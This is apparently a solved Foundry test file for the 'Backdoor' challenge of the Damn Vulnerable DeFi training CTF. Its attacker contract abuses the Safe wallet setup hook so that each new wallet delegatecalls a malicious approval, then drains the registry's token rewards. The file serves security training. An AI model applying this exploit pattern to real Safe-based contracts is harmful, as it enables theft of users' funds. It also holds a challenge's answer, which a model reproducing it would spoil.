// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {Safe} from "@safe-global/safe-smart-account/contracts/Safe.sol";
import {SafeProxyFactory} from "@safe-global/safe-smart-account/contracts/proxies/SafeProxyFactory.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {WalletRegistry} from "../../src/backdoor/WalletRegistry.sol";

contract BackdoorChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");
    address[] users = [makeAddr("alice"), makeAddr("bob"), makeAddr("charlie"), makeAddr("david")];

    uint256 constant AMOUNT_TOKENS_DISTRIBUTED = 40e18;

    DamnValuableToken token;
    Safe singletonCopy;
    SafeProxyFactory walletFactory;
    WalletRegistry walletRegistry;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);
        // Deploy Safe copy and factory
        singletonCopy = new Safe();
        walletFactory = new SafeProxyFactory();

        // Deploy reward token
        token = new DamnValuableToken();

        // Deploy the registry
        walletRegistry = new WalletRegistry(address(singletonCopy), address(walletFactory), address(token), users);

        // Transfer tokens to be distributed to the registry
        token.transfer(address(walletRegistry), AMOUNT_TOKENS_DISTRIBUTED);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public {
        assertEq(walletRegistry.owner(), deployer);
        assertEq(token.balanceOf(address(walletRegistry)), AMOUNT_TOKENS_DISTRIBUTED);
        for (uint256 i = 0; i < users.length; i++) {
            // Users are registered as beneficiaries
            assertTrue(walletRegistry.beneficiaries(users[i]));

            // User cannot add beneficiaries
            vm.expectRevert(bytes4(hex"82b42900")); // `Unauthorized()`
            vm.prank(users[i]);
            walletRegistry.addBeneficiary(users[i]);
        }
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_backdoor() public checkSolvedByPlayer {
        // Exploit code goes here
        BackdoorAttacker attacker =
            new BackdoorAttacker(users, walletFactory, walletRegistry, token, singletonCopy, recovery);
        attacker.attack();
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player must have executed a single transaction
        assertEq(vm.getNonce(player), 1, "Player executed more than one tx");

        for (uint256 i = 0; i < users.length; i++) {
            address wallet = walletRegistry.wallets(users[i]);

            // User must have registered a wallet
            assertTrue(wallet != address(0), "User didn't register a wallet");

            // User is no longer registered as a beneficiary
            assertFalse(walletRegistry.beneficiaries(users[i]));
        }

        // Recovery account must own all tokens
        assertEq(token.balanceOf(recovery), AMOUNT_TOKENS_DISTRIBUTED);
    }
}

contract BackdoorAttacker {
    address[] users;
    SafeProxyFactory factory;
    WalletRegistry registry;
    DamnValuableToken token;
    Safe singletonCopy;
    address recovery;

    constructor(
        address[] memory _users,
        SafeProxyFactory _factory,
        WalletRegistry _registry,
        DamnValuableToken _token,
        Safe _singletonCopy,
        address _recovery
    ) {
        users = _users;
        factory = _factory;
        registry = _registry;
        token = _token;
        singletonCopy = _singletonCopy;
        recovery = _recovery;
    }

    function attack() external {
        // set initializer data
        bytes memory initialData = abi.encodeWithSelector(this.maliciousApprove.selector, token, address(this));

        // create wallets for each user
        for (uint256 i = 0; i < users.length; i++) {
            // only one owner and threshold 1
            address[] memory owners = new address[](1);
            owners[0] = users[i];

            bytes memory initializer = abi.encodeWithSelector(
                singletonCopy.setup.selector,
                owners,
                uint256(1),
                address(this), // to call maliciousApprove
                initialData,
                address(0),
                address(0),
                uint256(0)
            );
            // create proxy with callback to registry
            factory.createProxyWithCallback(address(singletonCopy), initializer, i, registry);
            // transfer tokens from wallet to attacker contract
            address walletAddress = registry.wallets(users[i]);
            token.transferFrom(walletAddress, address(this), 10 ether);
        }
        // transfer all tokens to recovery address
        token.transfer(recovery, token.balanceOf(address(this)));
    }

    // address token should be as argument because proxy contract cannot read it same like address(this) == attack contract
    function maliciousApprove(DamnValuableToken _token, address _attacker) public {
        // approve the transfer of tokens to the attacker
        // hier cannot write address(this) because the call is delegatecall from safeProxy
        // if here is address(this) then it is proxy approve to itself
        _token.approve(_attacker, type(uint256).max);
    }
}
